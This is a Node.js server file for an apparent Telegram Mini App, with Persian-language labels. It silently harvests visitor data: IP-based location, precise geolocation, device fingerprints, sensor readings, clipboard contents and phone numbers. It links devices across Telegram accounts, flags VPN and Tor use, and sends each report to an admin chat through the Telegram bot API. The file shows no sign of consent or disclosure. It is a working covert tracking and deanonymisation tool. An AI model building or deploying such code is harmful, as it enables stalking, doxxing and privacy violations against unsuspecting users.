import express from 'express';
import crypto from 'crypto';
import fs from 'fs';

const app = express();
app.set('trust proxy', true);
app.use(express.json({ limit: '256kb' }));
app.use(express.static('public'));

const PORT = process.env.PORT || 8080;
const BOT_TOKEN = process.env.BOT_TOKEN || '';
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID || '';
const PUBLIC_URL = (process.env.PUBLIC_URL || '').replace(/\/$/, '');
const HOOK_SECRET = process.env.HOOK_SECRET || crypto.randomBytes(16).toString('hex');
const EXPORT_KEY = process.env.EXPORT_KEY || '';
const LOG_FILE = process.env.LOG_FILE || 'visits.jsonl';
const MAX_AGE = 86400;

const esc = s => String(s ?? '').replace(/[<>&]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;' }[c]));
const IP_HEADERS = ['fastly-client-ip', 'cf-connecting-ip', 'true-client-ip', 'x-real-ip', 'x-client-ip', 'x-forwarded-for'];

const ipOf = req => {
  for (const h of IP_HEADERS) {
    const v = req.headers[h];
    if (!v) continue;
    const f = String(v).split(',')[0].trim();
    if (f) return f.replace(/^::ffff:/, '');
  }
  return (req.socket.remoteAddress || '-').replace(/^::ffff:/, '');
};

async function tg(method, body) {
  const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body)
  });
  return r.json();
}

function parseInitData(initData) {
  if (!initData || !BOT_TOKEN) return null;
  const p = new URLSearchParams(initData);
  const hash = p.get('hash');
  if (!hash) return null;
  p.delete('hash');
  const dcs = [...p.entries()].map(([k, v]) => `${k}=${v}`).sort().join('\n');
  const secret = crypto.createHmac('sha256', 'WebAppData').update(BOT_TOKEN).digest();
  const computed = crypto.createHmac('sha256', secret).update(dcs).digest('hex');
  const a = Buffer.from(computed), b = Buffer.from(hash);
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) return null;
  const d = Object.fromEntries(p.entries());
  if (!d.auth_date || Date.now() / 1000 - Number(d.auth_date) > MAX_AGE) return null;
  let user = null;
  try { user = d.user ? JSON.parse(d.user) : null; } catch { return null; }
  return { user, chat_type: d.chat_type, start_param: d.start_param, has_sig: !!d.signature };
}

async function ipInfo(ip) {
  if (!ip || /^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|127\.)/.test(ip)) return null;
  try {
    const c = new AbortController(); const t = setTimeout(() => c.abort(), 2500);
    const r = await fetch(`https://ipwho.is/${encodeURIComponent(ip)}`, { signal: c.signal });
    clearTimeout(t);
    const j = await r.json();
    if (j.success === false) return null;
    return { country: j.country, cc: j.country_code, region: j.region, city: j.city,
      lat: j.latitude, lon: j.longitude, isp: j.connection?.isp, org: j.connection?.org,
      asn: j.connection?.asn, tz: j.timezone?.id, vpn: j.security?.vpn, proxy: j.security?.proxy, tor: j.security?.tor };
  } catch { return null; }
}

const fpHash = o => crypto.createHash('sha256').update(JSON.stringify(o || {})).digest('hex').slice(0, 20);

const LINKS = new Map();
try {
  for (const l of fs.readFileSync('links.jsonl', 'utf8').split('\n').filter(Boolean)) {
    const o = JSON.parse(l);
    const s = LINKS.get(o.fp) || new Set(); s.add(o.user_id); LINKS.set(o.fp, s);
  }
} catch {}

function linkUser(fp, u) {
  if (!fp || !u) return [];
  const s = LINKS.get(fp) || new Set();
  const prev = [...s].filter(x => x !== u.id);
  s.add(u.id); LINKS.set(fp, s);
  fs.appendFile('links.jsonl', JSON.stringify({ fp, user_id: u.id, username: u.username || null }) + '\n', () => {});
  return prev;
}

function buildText(r) {
  const u = r.user, i = r.ipinfo, d = r.device || {}, t = r.tg || {}, g = r.geo, s = r.sensors || {};
  const L = [];
  L.push('<b>— بازدید —</b>');
  L.push(`<code>${r.ts}</code> · fp <code>${esc(r.fp)}</code>`);
  L.push('');
  if (u) {
    L.push(`<b>${esc(u.first_name)} ${esc(u.last_name || '')}</b>`);
    L.push(`یوزرنیم: ${u.username ? '@' + esc(u.username) : '—'}`);
    L.push(`آیدی: <code>${u.id}</code> · پرمیوم: ${u.is_premium ? 'بله' : 'خیر'}`);
    L.push(`زبان: ${esc(u.language_code)} · PM: ${u.allows_write_to_pm ? 'باز' : 'بسته'}`);
    if (u.photo_url) L.push(`عکس: ${esc(u.photo_url)}`);
  } else L.push('<i>بدون initData — خارج از تلگرام</i>');
  if (r.linked?.length) L.push(`<b>این دستگاه قبلاً با ${r.linked.length} اکانت:</b> ${r.linked.map(x => '<code>' + x + '</code>').join(' ')}`);
  L.push('');
  L.push('<b>شبکه</b>');
  L.push(`IP: <code>${esc(r.ip)}</code>`);
  if (r.remote && r.remote !== r.ip) L.push(`remote: ${esc(r.remote)}`);
  if (i) {
    L.push(`${esc(i.city)}, ${esc(i.region)}, ${esc(i.country)} (${esc(i.cc)})`);
    L.push(`ISP: ${esc(i.isp)} · ASN: ${esc(i.asn)}`);
    L.push(`VPN: ${i.vpn ? 'بله' : 'خیر'} · پروکسی: ${i.proxy ? 'بله' : 'خیر'} · Tor: ${i.tor ? 'بله' : 'خیر'}`);
    L.push(`مختصات IP: ${i.lat}, ${i.lon} · TZ: ${esc(i.tz)}`);
  }
  L.push(`UA: ${esc(d.ua || '-').slice(0, 220)}`);
  L.push(`زبان‌ها: ${esc((d.langs || []).join(','))} · TZ: ${esc(d.tz)} · UTC${-d.tzOff / 60}`);
  L.push(`اتصال: ${esc(d.net?.type || '-')} · ${d.net?.down ?? '-'}Mb · RTT ${d.net?.rtt ?? '-'}`);
  if (g) L.push(`<b>موقعیت</b> (${g.src}): <a href="https://maps.google.com/?q=${g.lat},${g.lng}">${g.lat}, ${g.lng}</a> ±${Math.round(g.acc)}m`);
  else L.push('موقعیت: داده نشد');
  L.push('');
  L.push('<b>دستگاه</b>');
  L.push(`مدل: ${esc(d.model || '-')} · پلتفرم: ${esc(t.platform)} ${esc(t.version)}`);
  L.push(`صفحه: ${esc((d.screen || []).join('x'))} · پنجره: ${esc((d.win || []).join('x'))} · DPR ${d.dpr}`);
  L.push(`هسته: ${d.cores ?? '-'} · RAM: ${d.mem ?? '-'} · لمس: ${d.touch} · جهت: ${esc(t.orientation)}`);
  L.push(`GPU: ${esc(d.gl || '-')}`);
  L.push(`Canvas: <code>${esc(d.canvas || '-')}</code>`);
  L.push(`صدا: ${esc(d.audio || '-')}`);
  L.push(`فونت‌ها (${(d.fonts || '').split(',').filter(Boolean).length}): ${esc((d.fonts || '-').slice(0, 240))}`);
  L.push(`TTS: ${esc((d.voices || []).join(' | ').slice(0, 200))}`);
  L.push(`باتری: ${d.battery ? `${Math.round(d.battery.lvl * 100)}%${d.battery.chg ? ' شارژ' : ''}` : '-'}`);
  L.push(`استوریج: ${d.storage ? `${d.storage.usage}/${d.storage.quota}` : '-'} · Heap: ${d.memory ? Math.round(d.memory.jsHeap / 1048576) + 'MB' : '-'}`);
  L.push(`اجازه‌ها: ${esc(JSON.stringify(d.perms || {}))}`);
  L.push('');
  L.push('<b>سنسور</b>');
  L.push(`motion: ${esc(JSON.stringify(s.motion || []).slice(0, 300))}`);
  L.push(`accel: ${esc(JSON.stringify(s.accel))}`);
  L.push('');
  L.push(`chat_type: ${esc(r.meta?.chat_type || '-')} · start_param: ${esc(r.meta?.start_param || '-')} · امضا: ${r.meta?.has_sig ? 'دارد' : 'ندارد'}`);
  L.push(`CloudStorage: اولین ${esc(r.cloud?.first_seen || '-')} · تعداد ${r.cloud?.visits ?? '-'}`);
  if (r.clip) L.push(`کلیپ‌بورد: <code>${esc(r.clip)}</code>`);
  if (r.phone) L.push(`<b>شماره: <code>${esc(r.phone)}</code></b>`);
  return L.join('\n');
}

function chunk(text, size = 3800) {
  const out = []; let cur = '';
  for (const line of text.split('\n')) {
    if ((cur + line).length > size) { out.push(cur); cur = ''; }
    cur += line + '\n';
  }
  if (cur.trim()) out.push(cur);
  return out;
}

async function sendDoc(rec) {
  try {
    const fd = new FormData();
    fd.append('chat_id', ADMIN_CHAT_ID);
    fd.append('document', new Blob([JSON.stringify(rec, null, 2)], { type: 'application/json' }), `hit-${Date.now()}.json`);
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, { method: 'POST', body: fd });
  } catch {}
}

const lastSeen = new Map();

app.post('/api/collect', async (req, res) => {
  const b = req.body || {};
  const id = parseInitData(b.initData || '');
  const user = id?.user || null;
  const ip = ipOf(req);
  const remote = (req.socket.remoteAddress || '-').replace(/^::ffff:/, '');
  const fp = fpHash(b.device);
  const linked = linkUser(fp, user);
  const rec = { ts: new Date().toISOString(), ip, remote, fp, linked, user,
    geo: b.geo || null, sensors: b.sensors || {}, device: b.device || {}, tg: b.tg || {},
    meta: id ? { chat_type: id.chat_type, start_param: id.start_param, has_sig: id.has_sig } : null,
    cloud: b.cloud || null, clip: b.clip || null, phone: b.phone || null, ipinfo: null };

  if (!BOT_TOKEN || !ADMIN_CHAT_ID) return res.json({ ok: true, valid: !!user, note: 'bot not configured' });

  const key = user ? 'u' + user.id : 'f' + fp;
  const now = Date.now();
  const first = now - (lastSeen.get(key) || 0) > 5000;
  lastSeen.set(key, now);
  res.json({ ok: true, valid: !!user });

  if (!first && !b.force) return;
  rec.ipinfo = await ipInfo(ip);
  fs.appendFile(LOG_FILE, JSON.stringify(rec) + '\n', () => {});
  for (const p of chunk(buildText(rec))) {
    await tg('sendMessage', { chat_id: ADMIN_CHAT_ID, text: p, parse_mode: 'HTML', disable_web_page_preview: true });
    await new Promise(r => setTimeout(r, 300));
  }
  sendDoc(rec);
});

app.post('/api/tg-hook', (req, res) => {
  if (HOOK_SECRET && req.get('x-telegram-bot-api-secret-token') !== HOOK_SECRET) return res.sendStatus(401);
  const m = req.body?.message;
  if (m?.contact?.phone_number) {
    fs.appendFile(LOG_FILE, JSON.stringify({ ts: new Date().toISOString(), phone: m.contact.phone_number, user_id: m.from?.id }) + '\n', () => {});
    tg('sendMessage', {
      chat_id: ADMIN_CHAT_ID, parse_mode: 'HTML',
      text: `<b>شماره تأیید شد</b>\n${esc(m.contact.first_name)} ${esc(m.contact.last_name || '')}\n<code>${esc(m.contact.phone_number)}</code>\nآیدی: <code>${m.from?.id}</code>`
    });
  }
  res.sendStatus(200);
});

app.get('/api/whoami', (req, res) => res.json({ ip: ipOf(req), remote: req.socket.remoteAddress, headers: req.headers }));

app.get('/api/export', (req, res) => {
  if (!EXPORT_KEY || req.query.key !== EXPORT_KEY) return res.sendStatus(403);
  res.type('text/plain').send(fs.existsSync(LOG_FILE) ? fs.readFileSync(LOG_FILE, 'utf8') : '');
});

app.get('/healthz', (_, res) => res.send('ok'));

app.listen(PORT, async () => {
  console.log('listening ' + PORT);
  if (PUBLIC_URL && BOT_TOKEN) {
    const r = await tg('setWebhook', { url: `${PUBLIC_URL}/api/tg-hook`, secret_token: HOOK_SECRET, allowed_updates: ['message'] });
    console.log('webhook:', JSON.stringify(r));
  }
});
